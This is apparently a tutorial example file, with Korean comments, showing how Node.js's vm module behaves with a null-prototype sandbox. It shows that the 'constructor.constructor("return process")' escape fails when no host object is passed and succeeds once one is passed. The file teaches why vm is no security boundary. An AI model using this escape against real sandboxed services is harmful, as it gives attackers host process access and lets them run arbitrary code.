/**
 * 호스트 객체 전달 유무에 따른 탈출 가능 여부
 *
 * 실행: node examples/part5/5-2/5-2-5-null-prototype.js
 */
import vm from 'node:vm';

// 프로토타입 없는 샌드박스, 호스트 객체 미전달
const sandbox = Object.create(null);
const context = vm.createContext(sandbox);

try {
  // this.constructor.constructor는 존재하지만 컨텍스트 자체의 Function이다
  // 컨텍스트의 Function으로 만든 코드는 process에 접근 불가
  vm.runInContext(
    'this.constructor.constructor("return process")()',
    context
  );
} catch (err) {
  console.log('탈출 차단:', err.message);
  // ReferenceError: process is not defined
}

// 그러나 호스트 객체를 하나라도 전달하면 즉시 탈출 가능
const sandbox2 = Object.create(null);
sandbox2.config = { timeout: 5000 }; // 호스트에서 생성한 평범한 객체
const context2 = vm.createContext(sandbox2);

const proc = vm.runInContext(
  'config.constructor.constructor("return process")()',
  context2
);
console.log('탈출 성공:', proc.version); // v24.13.0
